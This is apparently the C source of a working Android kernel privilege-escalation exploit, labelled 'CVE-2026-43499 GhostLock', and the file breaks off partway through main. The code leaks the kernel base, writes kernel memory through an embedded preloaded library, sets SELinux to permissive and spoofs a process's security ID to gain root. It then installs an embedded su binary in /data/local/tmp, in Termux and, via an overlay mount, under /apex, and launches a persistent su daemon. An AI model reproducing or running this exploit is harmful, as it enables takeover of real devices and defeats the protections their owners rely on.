#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <string.h>
#include <dirent.h>
#include <signal.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <termios.h>
#include <sys/select.h>
#include <errno.h>
#include <stdint.h>
#include <grp.h>
#include <stdarg.h>
#include <sys/mount.h>
#include <sched.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <stddef.h>

extern const unsigned char jerblob_start[], jerblob_end[];
extern const unsigned char su_blob_start[], su_blob_end[];
#define STAGE_DIR_FALLBACK "/data/local/tmp"
#define TARGET_COMM "xpl_target"
#define FULL_CAPS_HEX "000001ffffffffff"
#define ORACLE_CTL_FIELD 0x3b66d90ULL
#define INIT_TASK_TASKS_PREV_OFF "36d4c80"
#define ZERO_PTR "ffffff8000000000"
#define ORACLE_DATA_FIELD 0x3b66d88ULL
#define ORACLE_MAXLEN_FIELD 0x3b66d8cULL
#define ORACLE_ORIG_DATA 0x3b66f40ULL
#define SCRATCH_IMG 0x42da000ULL

static uint64_t g_base;
static char g_log[1<<20];
static volatile pid_t g_vpid;
static uint64_t g_prot_old;
static uint32_t g_installd_sid;
static char g_work[256];
static char g_so[320];
static char g_logp[320];
static char g_loader[320];
static int g_use_loader;

struct vmsg {
  int r1,e1,r2,e2,r3,e3,uid,euid,gid,egid;
  char ctx[96];
  int ngroups;
  int groups[16];
  int data_ok;
  int data_n;
  char data_names[256];
  int exec_errno;
  int stdout_ret,stdout_errno,stderr_ret,stderr_errno;
  int open_errno,access_errno,exec_errno2,enforce_write_ret,pty_setup_errno;
};
struct shared_state {
  volatile int ready;
  volatile int stage;
  volatile int sid_ok;
  volatile int id_done;
  volatile int verify_done;
  volatile int exiting;
  volatile int go2;
  volatile int attempt_done;
  volatile int cmd_gen;
  volatile int vgen;
  volatile int abort;
  volatile int su_ready;
  struct vmsg m;
};

#define C_RST "\x1b[0m"
#define C_GREEN "\x1b[32m"
#define C_CYAN "\x1b[36m"
#define C_RED "\x1b[31m"
#define C_YELLOW "\x1b[33m"
static int cprintf(const char *fmt, ...) {
  const char *col="";
  if(!strncmp(fmt,"[+]",3)) col=C_GREEN;
  else if(!strncmp(fmt,"[*]",3)) col=C_CYAN;
  else if(!strncmp(fmt,"[-]",3)) col=C_RED;
  else if(strstr(fmt,"CVE-2026-43499 GhostLock")) col=C_YELLOW;
  else if(fmt[0]=='=') col=C_YELLOW;
  fputs(col,stdout);
  va_list ap; va_start(ap,fmt); int r=vfprintf(stdout,fmt,ap); va_end(ap);
  if(col[0]) fputs(C_RST,stdout);
  return r;
}
#define printf cprintf
static void die(const char *s){ printf("[-] %s\n",s); fflush(stdout); if(g_vpid>1){ kill(g_vpid,SIGKILL); waitpid(g_vpid,0,WNOHANG); } exit(1); }
static void wrfile(const char *p,const char *s){ int f=open(p,O_WRONLY|O_TRUNC); if(f>=0){ ssize_t r=write(f,s,strlen(s)); (void)r; close(f);} }
static int wait_flag(volatile int *p,int ms){ for(int i=0;i<ms/10;i++){ if(__atomic_load_n(p,__ATOMIC_ACQUIRE)) return 1; usleep(10000);} return __atomic_load_n(p,__ATOMIC_ACQUIRE)!=0; }
static void child_state(pid_t pid, volatile struct shared_state *sh){
  int st=0; pid_t r=waitpid(pid,&st,WNOHANG);
  printf("[*] child state: stage=%d ready=%d sid_ok=%d id_done=%d verify_done=%d exiting=%d waitpid=%d",sh->stage,sh->ready,sh->sid_ok,sh->id_done,sh->verify_done,sh->exiting,(int)r);
  if(r==pid){ if(WIFSIGNALED(st)) printf(" signaled=%d",WTERMSIG(st)); else if(WIFEXITED(st)) printf(" exited=%d",WEXITSTATUS(st)); }
  printf("\n");
}

static int dir_writable_path(const char *d){ return d && d[0] && access(d,W_OK)==0; }
static int copy_plain_file(const char *src,const char *dst,mode_t mode){
  int in=open(src,O_RDONLY|O_CLOEXEC); if(in<0) return 0;
  int out=open(dst,O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC,mode); if(out<0){ close(in); return 0; }
  char buf[65536]; int ok=1;
  for(;;){ ssize_t r=read(in,buf,sizeof buf); if(r<0&&errno==EINTR) continue; if(r<0){ok=0;break;} if(r==0) break; ssize_t off=0; while(off<r){ ssize_t w=write(out,buf+off,(size_t)(r-off)); if(w<0&&errno==EINTR) continue; if(w<=0){ok=0;break;} off+=w; } if(!ok) break; }
  close(in); close(out); fchmod(out,mode); return ok;
}
static void init_workdir(void){
  char exe[600]={0}, exedir[600]={0};
  ssize_t n=readlink("/proc/self/exe",exe,sizeof(exe)-1);
  if(n>0){ exe[n]=0; char *s=strrchr(exe,'/'); if(s){ *s=0; strncpy(exedir,exe,sizeof(exedir)-1); } }
  char cwd[600]={0}; if(!getcwd(cwd,sizeof(cwd))) cwd[0]=0;
  const char *cand[5]={exedir,getenv("TMPDIR"),getenv("HOME"),cwd,STAGE_DIR_FALLBACK};
  for(int i=0;i<5;i++){ if(dir_writable_path(cand[i])){ strncpy(g_work,cand[i],sizeof(g_work)-1); break; } }
  if(!g_work[0]) strncpy(g_work,STAGE_DIR_FALLBACK,sizeof(g_work)-1);
  size_t l=strlen(g_work); while(l>1 && g_work[l-1]=='/') g_work[--l]=0;
  snprintf(g_so,sizeof(g_so),"%s/stage_core.so",g_work);
  snprintf(g_logp,sizeof(g_logp),"%s/stage_core.log",g_work);
  snprintf(g_loader,sizeof(g_loader),"%s/stage_loader",g_work);
  setenv("TMPDIR",g_work,1);
  g_use_loader = strcmp(g_work,STAGE_DIR_FALLBACK)!=0;
  if(g_use_loader){
    struct stat st;
    if(!(stat(g_loader,&st)==0 && st.st_size>4096)){
      if(!copy_plain_file("/system/bin/toybox",g_loader,0755)) g_use_loader=0;
    }
  }
}
static void ensure_core(void){
  size_t sz=(size_t)(jerblob_end-jerblob_start); struct stat st;
  if(stat(g_so,&st)==0 && (size_t)st.st_size==sz) return;
  int sf=open(g_so,O_WRONLY|O_CREAT|O_TRUNC,0644); if(sf<0) return;
  const unsigned char *p=jerblob_start; size_t left=sz;
  while(left){ ssize_t w=write(sf,p,left); if(w<=0) break; p+=w; left-=w; } close(sf); chmod(g_so,0644);
}
static int read_comm(pid_t pid,char *out,int n){ char p[64]; snprintf(p,sizeof p,"/proc/%d/comm",(int)pid); int f=open(p,O_RDONLY); if(f<0) return 0; ssize_t r=read(f,out,n-1); close(f); if(r<=0) return 0; out[r]=0; char *nl=strchr(out,'\n'); if(nl) *nl=0; return 1; }
static int read_field(pid_t pid,const char *key,int *out){ char p[64]; snprintf(p,sizeof p,"/proc/%d/status",(int)pid); int f=open(p,O_RDONLY); if(f<0) return 0; char b[4096]; ssize_t r=read(f,b,sizeof(b)-1); close(f); if(r<=0) return 0; b[r]=0; char *s=strstr(b,key); if(!s) return 0; s+=strlen(key); while(*s==' '||*s=='\t') s++; *out=atoi(s); return 1; }
static void cleanup_orphans(void){
  for(int pass=0; pass<6; pass++){
    int killed=0; DIR *d=opendir("/proc"); if(!d) break; struct dirent *e;
    while((e=readdir(d))){
      if(e->d_name[0]<'1'||e->d_name[0]>'9') continue;
      pid_t pid=atoi(e->d_name); if(pid<=1||pid==getpid()) continue;
      char comm[64]={0}; if(!read_comm(pid,comm,sizeof comm)) continue;
      int do_kill=0;
      if(!strncmp(comm,"cve-exp",7)||!strncmp(comm,"cve43499",8)) do_kill=1;
      else if(!strcmp(comm,"true")||!strcmp(comm,"main")){ int ppid=0,uid=0; if(read_field(pid,"PPid:",&ppid)&&read_field(pid,"Uid:",&uid)&&ppid==1&&uid==2000) do_kill=1; }
      if(do_kill){ if(kill(pid,SIGKILL)==0) killed++; }
    }
    closedir(d); if(!killed) break; usleep(50000);
  }
  usleep(100000);
}
static int op(char **envs,int n){
  ensure_core();
  for(int attempt=0; attempt<12; attempt++){
    int lf=open(g_logp,O_WRONLY|O_CREAT|O_TRUNC,0666);
    pid_t c=fork();
    if(c==0){
      if(lf>=0){ dup2(lf,1); dup2(lf,2); if(lf>2) close(lf); }
      int dn=open("/dev/null",O_RDONLY); if(dn>=0){ dup2(dn,0); if(dn>2) close(dn); }
      setenv("LD_PRELOAD",g_so,1); setenv("EXP_LOG","1",1); setenv("EXPLOIT_ATTEMPTS","1",1); setenv("TMPDIR",g_work,1);
      setenv("JER_NO_TGKILL","1",1); setenv("JER_IGNORE_POISON","1",1); setenv("JER_SLOTWRITE","1",1); setenv("JER_SLOT_ONLY","1",1);
      for(int i=0;i<n;i+=2) setenv(envs[i],envs[i+1],1);
      execl(g_use_loader?g_loader:"/system/bin/true","true",(char*)0); _exit(127);
    }
    if(lf>=0) close(lf);
    int st=0; waitpid(c,&st,0);
    int f=open(g_logp,O_RDONLY); ssize_t r=0; if(f>=0){ r=read(f,g_log,sizeof(g_log)-1); close(f);} if(r<0) r=0; g_log[r]=0;
    char *p=strstr(g_log,"slide-kaslr-ok"); if(p){ char *b=strstr(p,"base="); if(b && g_base==0) g_base=strtoull(b+5,0,16); }
    int ok = strstr(g_log,"JER-SLOTWRITE") && strstr(g_log,"main: exploit chain complete") && strstr(g_log,"exploit completed");
    cleanup_orphans();
    if(ok) return 1;
    usleep(200000);
  }
  return 0;
}
static int read_boot_raw(char out[64]){ int f=open("/proc/sys/kernel/random/boot_id",O_RDONLY); if(f<0) return 0; ssize_t r=read(f,out,63); close(f); if(r<=0) return 0; out[r]=0; return 1; }
static uint64_t parse_uuid64(const char *s){
  unsigned char b[8]; int k=0;
  for(const char *p=s; *p && k<8; p++){
    if(*p=='-'||*p=='\n'||*p=='\r'||*p==' ') continue;
    int hi=-1,lo=-1; char c=*p;
    if(c>='0'&&c<='9') hi=c-'0'; else if(c>='a'&&c<='f') hi=c-'a'+10; else if(c>='A'&&c<='F') hi=c-'A'+10; else continue;
    if(++p){ char d=*p; if(d>='0'&&d<='9') lo=d-'0'; else if(d>='a'&&d<='f') lo=d-'a'+10; else if(d>='A'&&d<='F') lo=d-'A'+10; else break; }
    b[k++]=(unsigned char)((hi<<4)|lo);
  }
  if(k<8) return 0; uint64_t v=0; for(int i=7;i>=0;i--) v=(v<<8)|b[i]; return v;
}
static uint64_t read_val(void){ char b[64]; if(!read_boot_raw(b)) return 0; return parse_uuid64(b); }
static int write_qword(uint64_t addr,const char *vhex){
  char a[32]; snprintf(a,sizeof a,"%llx",(unsigned long long)addr);
  char *e[]={"JER_SLOT_LEFT",a,"JER_SLOT_V",(char*)vhex};
  return op(e,4);
}
static uint64_t read_ptr(uint64_t addr,const char *tag){
  char a[32]; snprintf(a,sizeof a,"%llx",(unsigned long long)addr);
  char *e[]={"JER_SLOT_V",a};
  if(!op(e,2)){ printf("[-] %s read op failed\n",tag); die("read op failed"); }
  return read_val();
}
static int oracle_read_ints(uint64_t addr,uint32_t *out,int maxn,int *cnt){
  char h[32]; snprintf(h,sizeof h,"%llx",(unsigned long long)addr);
  if(!write_qword(g_base+ORACLE_DATA_FIELD,h)){ printf("[-] oracle_set_data failed\n"); return 0; }
  int fd=open("/proc/sys/kernel/random/poolsize",O_RDONLY); if(fd<0){ printf("[-] poolsize open errno=%d\n",errno); return 0; }
  char buf[8192]; ssize_t n=read(fd,buf,sizeof(buf)-1); close(fd); if(n<=0){ printf("[-] poolsize read n=%zd errno=%d\n",n,errno); return 0; } buf[n]=0;
  int k=0; char *p=buf;
  while(k<maxn){ while(*p==' '||*p=='\t'||*p=='\n'||*p=='\r') p++; if(!*p) break; char *end=0; long v=strtol(p,&end,10); if(end==p) break; out[k++]=(uint32_t)v; p=end; }
  *cnt=k; return k>0;
}
static int oracle_read_u64s(uint64_t addr,uint64_t *out,int n){
  uint32_t ints[512]; int cnt=0;
  if(n<1 || n>250) return 0;
  if(!oracle_read_ints(addr,ints,2*n,&cnt) || cnt<2*n) return 0;
  for(int i=0;i<n;i++) out[i]=((uint64_t)ints[2*i+1]<<32)|(uint64_t)ints[2*i];
  return 1;
}
static int oracle_setup(void){
  char v[32];
  snprintf(v,sizeof v,"%llx",(unsigned long long)(g_base+ORACLE_ORIG_DATA));
  return write_qword(g_base+0x3b66d8cULL,v);
}
static int write_full(int fd,const void *buf,size_t n){ const char *p=buf; size_t done=0; while(done<n){ ssize_t w=write(fd,p+done,n-done); if(w<=0){ if(errno==EINTR) continue; return -1;} done+=w; } return (int)done; }
static int read_ctx(char *out,size_t n){
  out[0]=0; int cf=open("/proc/self/attr/current",O_RDONLY);
  if(cf<0){ snprintf(out,n,"open_err_%d",errno); return -1; }
  char b[128]; ssize_t r=read(cf,b,sizeof(b)-1); int e=errno; close(cf);
  if(r<=0){ snprintf(out,n,"read_err_%d",e); return -1; }
  b[r]=0; char *nl=strchr(b,'\n'); if(nl)*nl=0; strncpy(out,b,n-1); out[n-1]=0; return 0;
}

static void relay_pty(int pm){
  int fl=fcntl(pm,F_GETFL,0); fcntl(pm,F_SETFL,fl|O_NONBLOCK);
  int in_open=1; unsigned char buf[4096];
  for(;;){
    fd_set rf; FD_ZERO(&rf); if(in_open) FD_SET(0,&rf); FD_SET(pm,&rf);
    int maxfd=pm>0?pm:0; struct timeval tv={0,200000};
    int sr=select(maxfd+1,&rf,NULL,NULL,&tv);
    if(sr<0){ if(errno==EINTR) continue; break; }
    if(sr==0) continue;
    if(in_open && FD_ISSET(0,&rf)){
      ssize_t r=read(0,buf,sizeof buf);
      if(r>0){ ssize_t off=0; while(off<r){ ssize_t w=write(pm,buf+off,r-off); if(w>0) off+=w; else if(errno==EINTR) continue; else if(errno==EAGAIN){ usleep(1000); } else break; } }
      else if(r==0) in_open=0; else if(errno!=EAGAIN&&errno!=EINTR) in_open=0;
    }
    if(FD_ISSET(pm,&rf)){
      for(int k=0;k<32;k++){
        ssize_t r=read(pm,buf,sizeof buf);
        if(r>0){ ssize_t off=0; while(off<r){ ssize_t w=write(1,buf+off,r-off); if(w>0) off+=w; else if(errno==EINTR) continue; else break; } }
        else if(r<0 && errno==EINTR) continue;
        else if(r<0 && (errno==EAGAIN||errno==EWOULDBLOCK)) break;
        else return;
      }
    }
  }
}

static int write_exact_sid(uint64_t sec,uint32_t sid,uint32_t orig_osid,uint32_t *verified_sid){
  char h[32]; snprintf(h,sizeof h,"%llx",(unsigned long long)(0xffffff8000000000ULL|(uint64_t)sid));
  for(int t=0;t<4;t++){
    if(!write_qword(sec+4,h)){ printf("[-] sid write op failed sid=%u try=%d\n",sid,t+1); continue; }
    uint32_t a[8]; int c=0;
    if(!oracle_read_ints(sec,a,8,&c)||c<2) continue;
    printf("[*] tsec sid probe: sid=%u osid=%u (want exact %u)\n",a[1],a[0],sid);
    if(a[1]==sid && a[0]==orig_osid){ *verified_sid=sid; return 1; }
  }
  return 0;
}

static int op_helper(char **envs,int n){
  ensure_core();
  for(int attempt=0; attempt<3; attempt++){
    int lf=open(g_logp,O_WRONLY|O_CREAT|O_TRUNC,0666);
    pid_t c=fork();
    if(c==0){
      if(lf>=0){ dup2(lf,1); dup2(lf,2); if(lf>2) close(lf); }
      int dn=open("/dev/null",O_RDONLY); if(dn>=0){ dup2(dn,0); if(dn>2) close(dn); }
      setenv("LD_PRELOAD",g_so,1); setenv("EXP_LOG","1",1); setenv("EXPLOIT_ATTEMPTS","1",1); setenv("TMPDIR",g_work,1);
      setenv("JER_IGNORE_POISON","1",1); setenv("JER_HVC_HELPER","1",1); setenv("JER_HVC_RESTORE_FOPS","1",1);
      for(int i=0;i<n;i+=2) setenv(envs[i],envs[i+1],1);
      execl(g_use_loader?g_loader:"/system/bin/true","true",(char*)0); _exit(127);
    }
    if(lf>=0) close(lf);
    int st=0; waitpid(c,&st,0);
    int f=open(g_logp,O_RDONLY); ssize_t r=0; if(f>=0){ r=read(f,g_log,sizeof(g_log)-1); close(f);} if(r<0) r=0; g_log[r]=0;
    char *p=strstr(g_log,"slide-kaslr-ok"); if(p){ char *b=strstr(p,"base="); if(b && g_base==0) g_base=strtoull(b+5,0,16); }
    int ok = strstr(g_log,"exploit completed") != 0;
    cleanup_orphans();
    if(ok) return 1;
    usleep(200000);
  }
  return 0;
}

static int helper_batch_ok(const char *log,int want){
  int cnt=0; const char *p=log;
  while((p=strstr(p,"HVCH write addr="))){
    const char *nl=strchr(p,'\n'); const char *ok=strstr(p,"ok=1");
    if(!ok || (nl && ok>nl)) return 0;
    cnt++; p+=16;
  }
  const char *f=strstr(log,"HVCH FOPSRESTORE"); if(!f) return 0;
  const char *nl=strchr(f,'\n'); const char *ok=strstr(f,"ok=1");
  if(!ok || (nl && ok>nl)) return 0;
  return cnt==want;
}

static int find_installd_pid(void){
  DIR *d=opendir("/proc"); if(!d) return 0; int found=0; struct dirent *e;
  while((e=readdir(d))){
    if(e->d_name[0]<'1'||e->d_name[0]>'9') continue;
    pid_t pid=atoi(e->d_name); char comm[64]={0};
    if(!read_comm(pid,comm,sizeof comm)) continue;
    if(!strcmp(comm,"installd")){ found=(int)pid; break; }
  }
  closedir(d); return found;
}

int main(void){
  setbuf(stdout,0);
  init_workdir();
  printf("============================================\n");
  printf(" CVE-2026-43499 GhostLock - JER-AN20 full root (CAPEFF + SELinux sid)\n");
  printf("============================================\n");
  {
    char cwb[128]={0};
    int cf=open("/proc/self/attr/current",O_RDONLY|O_CLOEXEC);
    if(cf>=0){ ssize_t cr=read(cf,cwb,sizeof(cwb)-1); close(cf); if(cr>0){ char *q=strchr(cwb,'\n'); if(q)*q=0; } }
    int tf=open("/sys/kernel/tracing/tracing_on",O_WRONLY|O_CLOEXEC);
    int te=tf<0?errno:0;
    if(tf>=0){ if(write(tf,"1",1)!=1) te=errno; close(tf); }
    if(te){
      printf("[-] kernel tracing access denied (errno=%d), uid=%d context=%s\n",te,(int)getuid(),cwb);
      printf("[*] Termux runs as untrusted_app in its own mount/SELinux sandbox; tracefs KASLR leak needs shell domain.\n");
      if(getuid()>=10000){
        int have_adb=(system("adb get-state >/dev/null 2>&1")==0);
        if(have_adb){
          char exe[600]={0}; ssize_t n=readlink("/proc/self/exe",exe,sizeof(exe)-1); if(n>0) exe[n]=0;
          printf("[*] local adb device detected; relaunching under adb shell...\n");
          char cmd[1800];
          snprintf(cmd,sizeof cmd,"adb push '%s' /data/local/tmp/nova7p-root-full >/dev/null && adb shell 'chmod 755 /data/local/tmp/nova7p-root-full' && exec adb shell /data/local/tmp/nova7p-root-full",exe);
          execl("/system/bin/sh","sh","-c",cmd,(char*)0);
        }
        printf("[*] Direct Termux execution is blocked by SELinux; run via adb shell once per boot.\n");
        printf("[*] PC: adb push nova7p-root-full /data/local/tmp/ && adb shell /data/local/tmp/nova7p-root-full\n");
        printf("[*] On-device: enable Wireless debugging, pkg install android-tools, pair/connect adb, then rerun this binary.\n");
      }
      return 1;
    }
  }

  printf("[*] preparing kernel tracing...\n");
  wrfile("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable","1");
  wrfile("/sys/kernel/tracing/tracing_on","1");
  ensure_core();
  printf("[*] enabling all-type permissive SELinux policy...\n");
  int h1ok=0;
  for(int t=0;t<4 && !h1ok;t++){
    char *eh[]={"JER_HVC_SELINUX_SPOOF","1"};
    if(!op_helper(eh,2)){ printf("[-] helper stage try=%d failed\n",t+1); continue; }
    char *bp=strstr(g_log,"HVCH SPOOF ok=1 oldpolicy=");
    char *fp=strstr(g_log,"HVCH FOPSRESTORE");
    int fok = fp && strstr(fp,"ok=1");
    if(bp && fok){
      g_prot_old=strtoull(bp+strlen("HVCH SPOOF ok=1 oldpolicy="),0,16);
      if((g_prot_old>>56)==0xff) h1ok=1;
    }
  }
  if(!h1ok) die("SELinux permissive policy stage failed");
  printf("[+] SELinux all-type permissive policy active (original policy 0x%016llx)\n",(unsigned long long)g_prot_old);
  printf("[*] leaking kernel slide and planting task-tail read...\n");
  char *a1[]={"JER_VOFF",INIT_TASK_TASKS_PREV_OFF};
  uint64_t pre_tail=0;
  for(int t=0;t<4;t++){ if(!op(a1,2)) continue; pre_tail=read_val(); if((pre_tail>>48)==0xffffULL && !(pre_tail&7)) break; printf("[-] task-tail arm verify try=%d got %016llx\n",t+1,(unsigned long long)pre_tail); }
  if((pre_tail>>48)!=0xffffULL || (pre_tail&7)) die("slide/trigger failed (task-tail not armed)");
  printf("[+] kernel base : 0x%016llx (pre-fork tail=%016llx)\n",(unsigned long long)g_base,(unsigned long long)pre_tail);
  struct shared_state *sh=(struct shared_state*)mmap(NULL,sizeof(*sh),PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  if(sh==MAP_FAILED) die("mmap shared failed");
  memset(sh,0,sizeof(*sh));
  int p2c[2]; if(pipe(p2c)) die("pipe failed");
  int pm=posix_openpt(O_RDWR|O_NOCTTY); char ptyname[128]={0};
  if(pm>=0){ grantpt(pm); unlockpt(pm); char *sn=ptsname(pm); if(sn) snprintf(ptyname,sizeof ptyname,"%s",sn); fcntl(pm,F_SETFD,FD_CLOEXEC); }
  if(pm<0 || !ptyname[0]){ printf("[-] pty setup failed pm=%d errno=%d\n",pm,errno); die("pty setup failed"); }
  printf("[*] forking target (newest task)...\n");
  pid_t vpid=fork();
  if(vpid>0){ g_vpid=vpid; }
  if(vpid==0){
    close(pm);
    close(p2c[1]);
    setresgid(2000,2000,2000); setresuid(2000,2000,2000);
    prctl(PR_SET_NAME,TARGET_COMM,0,0,0);
    __atomic_store_n(&sh->ready,1,__ATOMIC_RELEASE);
    char ch; if(read(p2c[0],&ch,1)!=1){ __atomic_store_n(&sh->stage,99,__ATOMIC_RELEASE); _exit(2); }
    __atomic_store_n(&sh->stage,1,__ATOMIC_RELEASE);
    struct vmsg *m=&sh->m;
    char cb[128]; read_ctx(cb,sizeof cb);
    strncpy(m->ctx,cb,sizeof(m->ctx)-1);
    /* Validate the new SID by the real capability we need: read /data. */
    m->data_ok=0; m->data_n=0; m->data_names[0]=0;
    DIR *edd=opendir("/data");
    if(edd){ m->data_ok=1; int eused=0; struct dirent *ede; while((ede=readdir(edd)) && m->data_n<12){ int el=snprintf(m->data_names+eused,sizeof(m->data_names)-eused," %s",ede->d_name); if(el<=0) break; eused+=el; if(eused>=(int)sizeof(m->data_names)) break; m->data_n++; } closedir(edd); }
    int ok=m->data_ok;
    __atomic_store_n(&sh->sid_ok,1,__ATOMIC_RELEASE);
    if(!ok) __atomic_store_n(&sh->stage,11,__ATOMIC_RELEASE);
    __atomic_store_n(&sh->stage,2,__ATOMIC_RELEASE);
    {
      int cf=open("/proc/self/attr/current",O_WRONLY);
      if(cf>=0){ ssize_t sw=write(cf,"u:r:installd:s0",15); (void)sw; close(cf); }
    }
    gid_t gl[1]={0};
    for(;;){
      int gen=__atomic_load_n(&sh->cmd_gen,__ATOMIC_ACQUIRE);
      errno=0; m->r2=setresgid(0,0,0); m->e2=errno;
      if(m->r2==0){ __atomic_store_n(&sh->stage,3,__ATOMIC_RELEASE); break; }
      m->r1=0;m->e1=0;m->r3=0;m->e3=0; m->uid=getuid();m->euid=geteuid();m->gid=getgid();m->egid=getegid();
      __atomic_store_n(&sh->stage,20,__ATOMIC_RELEASE);
      __atomic_store_n(&sh->attempt_done,1,__ATOMIC_RELEASE);
      while(__atomic_load_n(&sh->cmd_gen,__ATOMIC_ACQUIRE)==gen){ if(__atomic_load_n(&sh->abort,__ATOMIC_ACQUIRE)) _exit(5); usleep(1000); }
    }
    errno=0; m->r1=setgroups(1,gl); m->e1=errno; __atomic_store_n(&sh->stage,4,__ATOMIC_RELEASE);
    errno=0; m->r3=setresuid(0,0,0); m->e3=errno; __atomic_store_n(&sh->stage,5,__ATOMIC_RELEASE);
    m->uid=getuid(); m->euid=geteuid(); m->gid=getgid(); m->egid=getegid();
    __atomic_store_n(&sh->id_done,1,__ATOMIC_RELEASE);
    while(!__atomic_load_n(&sh->go2,__ATOMIC_ACQUIRE)) usleep(1000);
    for(;;){
      __atomic_store_n(&sh->stage,6,__ATOMIC_RELEASE);
      read_ctx(m->ctx,sizeof m->ctx);
      gid_t gl2[16]; int gn=getgroups(16,gl2); if(gn<0) gn=0; if(gn>16) gn=16;
      m->ngroups=gn; for(int i=0;i<gn;i++) m->groups[i]=(int)gl2[i];
      m->data_ok=0; m->data_n=0; m->data_names[0]=0;
      DIR *dd=opendir("/data");
      if(dd){ m->data_ok=1; struct dirent *de; int used=0; while((de=readdir(dd)) && m->data_n<12){ int l=snprintf(m->data_names+used,sizeof(m->data_names)-used," %s",de->d_name); if(l<=0) break; used+=l; if(used>=(int)sizeof(m->data_names)) break; m->data_n++; } closedir(dd); }
      if(m->data_ok){
        errno=0; m->stdout_ret=(int)write(1,"\n[ROOTCHILD] stdout probe\n",26); m->stdout_errno=errno; errno=0; m->stderr_ret=(int)write(2,"[ROOTCHILD] stderr probe\n",25); m->stderr_errno=errno;
        if(getenv("JER_TEST_PERMISSIVE")){ int ef=open("/sys/fs/selinux/enforce",O_WRONLY); if(ef>=0){ ssize_t ew=write(ef,"0",1); m->enforce_write_ret=(ew==1)?0:errno; close(ef); } else m->enforce_write_ret=errno; }
      }
      int myv=__atomic_load_n(&sh->vgen,__ATOMIC_ACQUIRE);
      __atomic_store_n(&sh->verify_done,1,__ATOMIC_RELEASE);
      if(m->data_ok) break;
      while(__atomic_load_n(&sh->vgen,__ATOMIC_ACQUIRE)==myv){ if(__atomic_load_n(&sh->abort,__ATOMIC_ACQUIRE)) _exit(5); usleep(1000); }
    }
    close(p2c[0]);
    errno=0; m->pty_setup_errno=0;
    size_t su_size=(size_t)(su_blob_end-su_blob_start);
    int local_ok=0;
    unlink("/data/local/tmp/su");
    int lf=open("/data/local/tmp/su",O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC,0755);
    if(lf>=0){
      const unsigned char *p=su_blob_start; size_t left=su_size; local_ok=1;
      while(left){ ssize_t w=write(lf,p,left); if(w<0&&errno==EINTR) continue; if(w<=0){ local_ok=0; break;} p+=w; left-=(size_t)w; }
      fchmod(lf,0755); close(lf);
    }
    if(!local_ok) m->pty_setup_errno=errno?errno:1;
    {
      const char *tp="/data/data/com.termux/files/usr/bin";
      struct stat tst;
      if(stat(tp,&tst)==0 && S_ISDIR(tst.st_mode)){
        char tdst[300]; snprintf(tdst,sizeof tdst,"%s/su",tp);
        int tf=open(tdst,O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC,0755);
        if(tf>=0){
          const unsigned char *p=su_blob_start; size_t left=su_size; int tok=1;
          while(left){ ssize_t w=write(tf,p,left); if(w<0&&errno==EINTR) continue; if(w<=0){ tok=0; break;} p+=w; left-=(size_t)w; }
          fchmod(tf,0755); int co=fchown(tf,tst.st_uid,tst.st_gid); (void)co; close(tf);
          if(!tok) m->pty_setup_errno=errno?errno:4;
        }
      }
    }
    int adbd=-1; DIR *pd=opendir("/proc");
    if(pd){ struct dirent *de; while((de=readdir(pd))){ if(de->d_name[0]<'1'||de->d_name[0]>'9') continue; char cp[64],cn[32]={0}; snprintf(cp,sizeof cp,"/proc/%s/comm",de->d_name); int cf=open(cp,O_RDONLY|O_CLOEXEC); if(cf<0) continue; ssize_t rn=read(cf,cn,sizeof(cn)-1); close(cf); if(rn>0){ char *nl=strchr(cn,'\n'); if(nl)*nl=0; if(!strcmp(cn,"adbd")){ adbd=atoi(de->d_name); break; } } } closedir(pd); }
    if(adbd>0){
      char nsp[64]; snprintf(nsp,sizeof nsp,"/proc/%d/ns/mnt",adbd);
      int nf=open(nsp,O_RDONLY|O_CLOEXEC);
      if(nf>=0 && setns(nf,CLONE_NEWNS)==0){
        close(nf);
        mount(NULL,"/",NULL,MS_REC|MS_PRIVATE,NULL);
        if(access("/apex/com.android.art/bin/su",X_OK)!=0){
          mkdir("/data/local/tmp/su_ovl_up",0755); mkdir("/data/local/tmp/su_ovl_wk",0755);
          char opts[512]; snprintf(opts,sizeof opts,"lowerdir=/apex/com.android.art/bin,upperdir=/data/local/tmp/su_ovl_up,workdir=/data/local/tmp/su_ovl_wk");
          if(mount("overlay","/apex/com.android.art/bin","overlay",0,opts)!=0){ m->pty_setup_errno=errno; }
        }
        unlink("/apex/com.android.art/bin/su");
        int af=open("/apex/com.android.art/bin/su",O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC,0755);
        if(af>=0){
          const unsigned char *p=su_blob_start; size_t left=su_size; int ok=1;
          while(left){ ssize_t w=write(af,p,left); if(w<0&&errno==EINTR) continue; if(w<=0){ ok=0; break;} p+=w; left-=(size_t)w; }
          fchmod(af,0755); close(af); if(!ok) m->pty_setup_errno=errno?errno:2;
        } else { m->pty_setup_errno=errno?errno:3; }
      } else { if(nf>=0) close(nf); }
    }
    __atomic_store_n(&sh->su_ready,1,__ATOMIC_RELEASE);
    __atomic_store_n(&sh->stage,8,__ATOMIC_RELEASE);
    __atomic_store_n(&sh->exiting,1,__ATOMIC_RELEASE);
    {
      int dn=open("/dev/null",O_RDONLY|O_CLOEXEC); if(dn>=0){ dup2(dn,0); if(dn>2) close(dn); }
      int lgf=open("/data/local/tmp/su_daemon.log",O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC,0644);
      if(lgf>=0){ dup2(lgf,1); dup2(lgf,2); if(lgf>2) close(lgf); }
    }
    execl("/data/local/tmp/su","su","--daemon",(char*)0);
    m->exec_errno=errno; __atomic_store_n(&sh->stage,7,__ATOMIC_RELEASE);
    _exit(127);
  }
  close(p2c[0]);
  if(!wait_flag(&sh->ready,5000)){ child_state(vpid,sh); die("victim not ready"); }
  printf("[*] target child ready, comm=%s\n",TARGET_COMM);
  uint64_t node=read_val();
  if((node>>48)!=0xffffULL || (node&7)) die("bad task tail pointer");
  uint64_t task=node-0x538ULL;
  printf("[+] target task : 0x%016llx  pid=%d\n",(unsigned long long)task,vpid);
  printf("[*] setting up bulk read oracle...\n");
